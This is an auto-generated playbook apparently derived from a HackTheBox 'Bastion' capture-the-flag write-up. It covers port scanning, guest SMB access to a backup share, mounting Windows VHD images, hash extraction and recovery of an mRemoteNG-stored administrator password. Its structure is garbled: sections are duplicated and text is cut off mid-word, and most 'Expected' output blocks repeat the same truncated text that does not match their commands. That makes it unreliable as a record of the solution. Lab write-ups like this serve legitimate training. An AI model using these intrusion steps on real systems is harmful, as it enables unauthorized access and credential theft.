# Bastion

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-01AA3A0D9987ADEB`
> Repository: siunam321/CTF-Writeups
> Original path: HackTheBox/Bastion/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/HackTheBox/Bastion/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `disk_forensics`
**Platform:** Unknown
**Difficulty:** 

## Description

Welcome to my another writeup! In this HackTheBox Bastion machine, you'll learn: Mounting Virutal Hard Disk image via guestmount, extracting NTLM hashes via SAM and SYSTEM files and crack them via samdump2, privilege escalation via mRemoteNG's insecure password storage, and more! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★★☆☆☆☆☆☆☆

## Concept

Welcome to my another writeup! In this HackTheBox Bastion machine, you'll learn: Mounting Virutal Hard Disk image via guestmount, extracting NTLM hashes via SAM and SYSTEM files and crack them via samdump2, privilege escalation via mRemoteNG's insecure password storage, and more! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★★☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Bastion and recover the flag.

## Prerequisites

- Install: sudo apt-get install libguestfs-tools

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Service Enumeration
- SMB on TCP port 445
- SMB on TCP port 445 (command 2)
- Initial Foothold

## Tools

nmap, python, file, john, radare2, smbclient

## Phases

### enumeration: Service Enumeration

Create 2 environment variables for future use: As usual, scan the machine for open ports via rustscan and nmap! Rustscan: nmap UDP port scan: According to rustscan and nmap result, the target machine has 13 port are opened:

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Bastion)-[2023.08.04|13:04:09(HKT)]
└> export RHOSTS={target_ip}
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Bastion)-[2023.08.04|13:04:12(HKT)]
└> export LHOST=`ifconfig tun0 | grep -E 'inet [0-9]+\.[0-9]+\.[0-9]+\.[0-9]' | cut -d' ' -f10`
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Bastion)-[2023.08.04|13:04:40(HKT)]
└> mkdir scanning; rustscan --ulimit 5000 -b 4500 -t 2000 --range 1-65535 $RHOSTS -- -sC -sV -Pn -oN scanning/rustscan.txt
[...]
Open {target_ip}:22
Open {target_ip}:135
Open {target_ip}:139
Open {target_ip}:445
Open {target_ip}:5985
Open {target_ip}:47001
Open {target_ip}:49666
Open {target_ip}:49664
Open {target_ip}:49665
Open {target_ip}:49669
Open {target_ip}:49668
Open {target_ip}:49667
Open {target_ip}:49670
[...]
PORT      STATE SERVICE     REASON  VERSION
22/tcp    open  ssh         syn-ack OpenSSH for_Windows_7.9 (protocol 2.0)
| ssh-hostkey: 
|   2048 3a:56:ae:75:3c:78:0e:c8:56:4d:cb:1c:22:bf:45:8a (RSA)
| ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC3bG3TRRwV6dlU1lPbviOW+3fBC7wab+KSQ0Gyhvf9Z1OxFh9v5e6GP4rt5Ss76ic1oAJPIDvQwGlKdeUEnjtEtQXB/78Ptw6IPPPPwF5dI1W4GvoGR4MV5Q6CPpJ6HLIJdvAcn3isTCZgoJT69xRK0ymPnqUqaB+/ptC4xvHmW9ptHdYjDOFLlwxg17e7Sy0CA67PW/nXu7+OKaIOx0lLn8QPEcyrYVCWAqVcUsgNNAjR4h1G7tYLVg3SG
...
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Bastion)-[2023.08.04|13:04:42(HKT)]
└> sudo nmap -sU -Pn $RHOSTS -oN scanning/nmap-udp-top1000.txt
[...]
PORT     STATE         SERVICE
123/udp  open|filtere

### analysis: SMB on TCP port 445

Enumerate shares as Guest user: Non-default share: Backups Check share Backups: note.txt: Interesting things in WindowsImageBackup\: Looks like it's a backup Windows image for host L4mpje-PC.

```bash
smb: \> get note.txt
getting file \note.txt of size 116 as note.txt (0.7 KiloBytes/sec) (average 0.7 KiloBytes/sec)
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Bastion)-[2023.08.04|13:08:38(HKT)]
└> cat note.txt

Sysadmins: please don't transfer the entire backup file locally, the VPN to the subsidiary office is too slow.
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Bastion)-[2023.08.04|13:07:18(HKT)]
└> smbmap -H $RHOSTS -u 'Guest' -p ''   
[+] IP: {target_ip}:445	Name: {target_ip}                                      
        Disk                                                  	Permissions	Comment
	----                                                  	-----------	-------
	ADMIN$                                            	NO ACCESS	Remote Admin
	Backups                                           	READ, WRITE	
	C$                                                	NO ACCESS	Default share
	IPC$                                              	READ ONLY	Remote IPC
...
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Bastion)-[2023.08.04|13:07:55(HKT)]
└> smbclient //$RHOSTS/Backups
Password for [WORKGROUP\siunam]:
Try "help" to get a list of possible commands.
smb: \> dir
  .                                   D        0  Fri Aug  4 13:07:20 2023
  ..                                  D        0  Fri Aug  4 13:07:20 2023
  note.txt                           AR      116  Tue Apr 16 18:10:09 2019
  SDT65CB.tmp                         A        0  Fri Feb 22 20:43:08 2019
  WindowsImageBackup                 Dn        0  Fri

### analysis: SMB on TCP port 445 (command 2)

Enumerate shares as Guest user: Non-default share: Backups Check share Backups: note.txt: Interesting things in WindowsImageBackup\: Looks like it's a backup Windows image for host L4mpje-PC.

```bash
smb: \> dir WindowsImageBackup\
  .                                  Dn        0  Fri Feb 22 20:44:02 2019
  ..                                 Dn        0  Fri Feb 22 20:44:02 2019
  L4mpje-PC                          Dn        0  Fri Feb 22 20:45:32 2019

		5638911 blocks of size 4096. 1178813 blocks available
smb: \> dir WindowsImageBackup\L4mpje-PC\
  .                                  Dn        0  Fri Feb 22 20:45:32 2019
  ..                                 Dn        0  Fri Feb 22 20:45:32 2019
  Backup 2019-02-22 124351           Dn        0  Fri Feb 22 20:45:32 2019
  Catalog                            Dn        0  Fri Feb 22 20:45:32 2019
  MediaId                            An       16  Fri Feb 22 20:44:02 2019
  SPPMetadataCache                   Dn        0  Fri Feb 22 20:45:32 2019
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Bastion)-[2023.08.04|13:07:18(HKT)]
└> smbmap -H $RHOSTS -u 'Guest' -p ''   
[+] IP: {target_ip}:445	Name: {target_ip}                                      
        Disk                                                  	Permissions	Comment
	----                                                  	-----------	-------
	ADMIN$                                            	NO ACCESS	Remote Admin
	Backups                                           	READ, WRITE	
	C$                                                	NO ACCESS	Default share
	IPC$                                              	READ ONLY	Remote IPC
...
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Bastion)-[2023.08.04|13:07:55(HKT)]
└> smbclient //$RHOSTS/Backups
Password for [WORKGROUP\siunam]:
Try "help" to get a list of possible commands.
smb: \> dir
  .                                   D        0  Fri Aug  4 13:07:20 2023
  ..                                  D        0  Fri Aug  4 13:07:20 2023
  note.txt                           AR      116  Tue Apr 16 18:10:09 2019
  SDT65CB.tmp                         A        0  Fri Feb 22 20:43:08 2019
  WindowsImageBackup                 Dn        0  Fri

### exploitation: Initial Foothold

However, according to the sysadmins in note.txt, we shouldn't download the entire backup files locally. So, we can just mount the SMB share to our attacker machine: Then, in the WindowsImageBackup directory, we found 2 .vhd files, which are Virtual Hard Disk image: In Windows, users can backup the entire system and saved it as a .vhd file. According to HackTricks, we can use guestmount to mount the Windows disk image: Mount the largest images: We can now explore the backup image's file system! E

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Bastion)-[2023.08.04|14:21:41(HKT)]
└> file /mnt/smb/WindowsImageBackup/L4mpje-PC/Backup\ 2019-02-22\ 124351/*.vhd
/mnt/smb/WindowsImageBackup/L4mpje-PC/Backup 2019-02-22 124351/9b9cfbc3-369e-11e9-a17c-806e6f6e6963.vhd: Microsoft Disk Image, Virtual Server or Virtual PC, Creator vsim 1.1 (W2k) Fri Feb 22 12:44:00 2019, 104970240 bytes, CHS 1005/12/17, State 0x1
/mnt/smb/WindowsImageBackup/L4mpje-PC/Backup 2019-02-22 124351/9b9cfbc4-369e-11e9-a17c-806e6f6e6963.vhd: Microsoft Disk Image, Virtual Server or Virtual PC, Creator vsim 1.1 (W2k) Fri Feb 22 12:44:01 2019, 15999492096 bytes, CHS 31001/16/63, State 0x1
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Bastion)-[2023.08.04|14:20:08(HKT)]
└> sudo mkdir /mnt/smb
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Bastion)-[2023.08.04|14:20:30(HKT)]
└> sudo mount //$RHOSTS/Backups /mnt/smb
Password for root@//{target_ip}/Backups: 

┌[siunam♥Mercury]-(~/ctf/htb/Machines/Bastion)-[2023.08.04|14:21:02(HKT)]
└> ls -lah /mnt/smb 
total 8.5K
drwxr-xr-x 2 root root 4.0K Aug  4 13:07 .
drwxr-xr-x 4 root root 4.0K Aug  4 14:20 ..
-r-xr-xr-x 1 root root  116 Apr 16  2019 note.txt
-rwxr-xr-x 1 root root    0 Feb 22  2019 SDT65CB.tmp
drwxr-xr-x 2 root root    0 Feb 22  2019 WindowsImageBackup
...
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Bastion)-[2023.08.04|14:31:21(HKT)]
└> sudo zsh
┌[root♥Mercury]-(/home/siunam/ctf/htb/Machines/Bastion)-[2023.08.04|14:31:22(HKT)]
└> cd /mnt/vhd           
┌[root♥Mercury]-(/mnt/vhd)-[2023.08.04|14:31:30(HKT)]
└> ls -lah                  
total 2.0G
drwxrwxrwx 1 root root  12K Feb 22  2019  .
drwxr-xr-x 4 root root 4.0K Aug  4 14:22  ..
drwxrwxrwx 1 root root    0 Feb 22  2019 '$Recycle.Bin'
-rwxrwxrwx 1 root root   24 Jun 11  2009  autoexec.bat
-rwxrwxrwx 1 root root   10 Jun 11  2009  config.sys
lrwxrwxrwx 2 root root   14 Jul 14  2009 '

### exploitation: Initial Foothold (command 2)

However, according to the sysadmins in note.txt, we shouldn't download the entire backup files locally. So, we can just mount the SMB share to our attacker machine: Then, in the WindowsImageBackup directory, we found 2 .vhd files, which are Virtual Hard Disk image: In Windows, users can backup the entire system and saved it as a .vhd file. According to HackTricks, we can use guestmount to mount the Windows disk image: Mount the largest images: We can now explore the backup image's file system! E

```bash
sudo apt-get install libguestfs-tools
guestmount --add NAME.vhd --inspector --ro /mnt/vhd #For read-only, create first /mnt/vhd
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Bastion)-[2023.08.04|14:20:08(HKT)]
└> sudo mkdir /mnt/smb
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Bastion)-[2023.08.04|14:20:30(HKT)]
└> sudo mount //$RHOSTS/Backups /mnt/smb
Password for root@//{target_ip}/Backups: 

┌[siunam♥Mercury]-(~/ctf/htb/Machines/Bastion)-[2023.08.04|14:21:02(HKT)]
└> ls -lah /mnt/smb 
total 8.5K
drwxr-xr-x 2 root root 4.0K Aug  4 13:07 .
drwxr-xr-x 4 root root 4.0K Aug  4 14:20 ..
-r-xr-xr-x 1 root root  116 Apr 16  2019 note.txt
-rwxr-xr-x 1 root root    0 Feb 22  2019 SDT65CB.tmp
drwxr-xr-x 2 root root    0 Feb 22  2019 WindowsImageBackup
...
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Bastion)-[2023.08.04|14:31:21(HKT)]
└> sudo zsh
┌[root♥Mercury]-(/home/siunam/ctf/htb/Machines/Bastion)-[2023.08.04|14:31:22(HKT)]
└> cd /mnt/vhd           
┌[root♥Mercury]-(/mnt/vhd)-[2023.08.04|14:31:30(HKT)]
└> ls -lah                  
total 2.0G
drwxrwxrwx 1 root root  12K Feb 22  2019  .
drwxr-xr-x 4 root root 4.0K Aug  4 14:22  ..
drwxrwxrwx 1 root root    0 Feb 22  2019 '$Recycle.Bin'
-rwxrwxrwx 1 root root   24 Jun 11  2009  autoexec.bat
-rwxrwxrwx 1 root root   10 Jun 11  2009  config.sys
lrwxrwxrwx 2 root root   14 Jul 14  2009 '

### exploitation: Initial Foothold (command 3)

However, according to the sysadmins in note.txt, we shouldn't download the entire backup files locally. So, we can just mount the SMB share to our attacker machine: Then, in the WindowsImageBackup directory, we found 2 .vhd files, which are Virtual Hard Disk image: In Windows, users can backup the entire system and saved it as a .vhd file. According to HackTricks, we can use guestmount to mount the Windows disk image: Mount the largest images: We can now explore the backup image's file system! E

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Bastion)-[2023.08.04|14:22:47(HKT)]
└> sudo mkdir /mnt/vhd
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Bastion)-[2023.08.04|14:29:10(HKT)]
└> sudo guestmount --add /mnt/smb/WindowsImageBackup/L4mpje-PC/Backup\ 2019-02-22\ 124351/9b9cfbc4-369e-11e9-a17c-806e6f6e6963.vhd --inspector --ro /mnt/vhd
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Bastion)-[2023.08.04|14:20:08(HKT)]
└> sudo mkdir /mnt/smb
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Bastion)-[2023.08.04|14:20:30(HKT)]
└> sudo mount //$RHOSTS/Backups /mnt/smb
Password for root@//{target_ip}/Backups: 

┌[siunam♥Mercury]-(~/ctf/htb/Machines/Bastion)-[2023.08.04|14:21:02(HKT)]
└> ls -lah /mnt/smb 
total 8.5K
drwxr-xr-x 2 root root 4.0K Aug  4 13:07 .
drwxr-xr-x 4 root root 4.0K Aug  4 14:20 ..
-r-xr-xr-x 1 root root  116 Apr 16  2019 note.txt
-rwxr-xr-x 1 root root    0 Feb 22  2019 SDT65CB.tmp
drwxr-xr-x 2 root root    0 Feb 22  2019 WindowsImageBackup
...
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Bastion)-[2023.08.04|14:31:21(HKT)]
└> sudo zsh
┌[root♥Mercury]-(/home/siunam/ctf/htb/Machines/Bastion)-[2023.08.04|14:31:22(HKT)]
└> cd /mnt/vhd           
┌[root♥Mercury]-(/mnt/vhd)-[2023.08.04|14:31:30(HKT)]
└> ls -lah                  
total 2.0G
drwxrwxrwx 1 root root  12K Feb 22  2019  .
drwxr-xr-x 4 root root 4.0K Aug  4 14:22  ..
drwxrwxrwx 1 root root    0 Feb 22  2019 '$Recycle.Bin'
-rwxrwxrwx 1 root root   24 Jun 11  2009  autoexec.bat
-rwxrwxrwx 1 root root   10 Jun 11  2009  config.sys
lrwxrwxrwx 2 root root   14 Jul 14  2009 '

### analysis: bastion\\l4mpje to bastion\\Administrator

After gaining initial foothold on the target machine, we can escalate our privilege. To do so, we need to enumerate the system. Local users: Non-default local user: L4mpje User L4mpje details: No other group membership other than the default Users. System information: Hmm... Access denied... Maybe the system is harden, so that low privilege users can't use a certain commands. After I enumerated installed software, I found something stands out: The mRemoteNG is kinda sussy. According to mRemoteNG

```bash
l4mpje@BASTION C:\Users\L4mpje>systeminfo
ERROR: Access denied
```

**Expected:** l4mpje@BASTION C:\Users\L4mpje>net user                                                                    
[...]
-------------------------------------------------------------------------------                            
Administrator            DefaultAccount           Guest                                                    
L4mpje
...
l4mpje@BASTION C:\Users\L4mpje>net user L4mpje                                                             
User name                    L4mpje                                                                        
Full Name                    L4mpje                                                                        
[...]
Local Group Memberships      *Users                                                                        
Global Group memberships     *None
...
l4mpje@BASTION C:\Users\L4mpje>dir "C:\Program Files (x86)"                                                
[...]                                                                 
16-07-2016  15:23              Common Files                                                           
23-02-2019  10:38              Internet Explorer

### analysis: bastion\\l4mpje to bastion\\Administrator (command 2)

After gaining initial foothold on the target machine, we can escalate our privilege. To do so, we need to enumerate the system. Local users: Non-default local user: L4mpje User L4mpje details: No other group membership other than the default Users. System information: Hmm... Access denied... Maybe the system is harden, so that low privilege users can't use a certain commands. After I enumerated installed software, I found something stands out: The mRemoteNG is kinda sussy. According to mRemoteNG

```bash
l4mpje@BASTION C:\Users\L4mpje>dir C:\Users\L4mpje\Appdata\Local\mRemoteNG\mRemoteNG.exe_Url_pjpxdehxpaaorq
g2thmuhl11a34i3ave
 Volume in drive C has no label.
 Volume Serial Number is 1B7D-E692

 Directory of C:\Users\L4mpje\Appdata\Local\mRemoteNG\mRemoteNG.exe_Url_pjpxdehxpaaorqg2thmuhl11a34i3ave

22-02-2019  15:01              .
22-02-2019  15:01              ..
22-02-2019  15:03              1.76.11.40527
```

**Expected:** l4mpje@BASTION C:\Users\L4mpje>net user                                                                    
[...]
-------------------------------------------------------------------------------                            
Administrator            DefaultAccount           Guest                                                    
L4mpje
...
l4mpje@BASTION C:\Users\L4mpje>net user L4mpje                                                             
User name                    L4mpje                                                                        
Full Name                    L4mpje                                                                        
[...]
Local Group Memberships      *Users                                                                        
Global Group memberships     *None
...
l4mpje@BASTION C:\Users\L4mpje>dir "C:\Program Files (x86)"                                                
[...]                                                                 
16-07-2016  15:23              Common Files                                                           
23-02-2019  10:38              Internet Explorer

### analysis: bastion\\l4mpje to bastion\\Administrator (command 3)

After gaining initial foothold on the target machine, we can escalate our privilege. To do so, we need to enumerate the system. Local users: Non-default local user: L4mpje User L4mpje details: No other group membership other than the default Users. System information: Hmm... Access denied... Maybe the system is harden, so that low privilege users can't use a certain commands. After I enumerated installed software, I found something stands out: The mRemoteNG is kinda sussy. According to mRemoteNG

Documented artifact:
                                                                     

    <Node Name="DC" Type="Connection" Descr="" Icon="mRemoteNG" Panel="General" Id="500e7d58-662a-44d4-aff0-3a4f547a3fee" Username="Administrator" Domain="" Password=<REDACTED_SECRET>" Hostname="127.0.0.1" Protocol="RDP"[...]

**Expected:** l4mpje@BASTION C:\Users\L4mpje>net user                                                                    
[...]
-------------------------------------------------------------------------------                            
Administrator            DefaultAccount           Guest                                                    
L4mpje
...
l4mpje@BASTION C:\Users\L4mpje>net user L4mpje                                                             
User name                    L4mpje                                                                        
Full Name                    L4mpje                                                                        
[...]
Local Group Memberships      *Users                                                                        
Global Group memberships     *None
...
l4mpje@BASTION C:\Users\L4mpje>dir "C:\Program Files (x86)"                                                
[...]                                                                 
16-07-2016  15:23              Common Files                                                           
23-02-2019  10:38              Internet Explorer

### analysis: Rooted

root.txt:

**Expected:** administrator@BASTION C:\Users\Administrator\Desktop>type root.txt                                         
{Redacted}

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `HackTheBox/Bastion/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/HackTheBox/Bastion/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
